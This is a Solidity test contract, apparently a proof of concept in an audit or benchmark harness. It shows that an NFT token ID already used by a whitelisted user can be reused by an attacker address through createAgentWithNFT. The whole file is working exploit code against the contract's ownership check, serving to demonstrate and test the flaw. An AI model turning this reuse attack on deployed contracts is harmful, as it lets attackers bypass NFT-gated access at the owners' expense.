// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L06_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private whitelisted = address(0xBEEF);
    address private attacker = address(0xCAFE);
    uint256 private constant TOKEN_ID = 1;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(whitelisted);

        nft.mint(whitelisted, TOKEN_ID);

        vm.prank(whitelisted);
        blueprint.createAgentWithWhitelistUsers(
            bytes32("p1"), "proposal", address(0), "url", TOKEN_ID
        );

        // Simulate the NFT moving to the attacker after the whitelisted user consumed it.
        nft.mint(attacker, TOKEN_ID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                bytes32("p2"),
                "proposal2",
                address(0),
                "url2",
                TOKEN_ID
            )
        );

        assertTrue(ok, "tokenId reuse via createAgentWithNFT should succeed");
    }
}
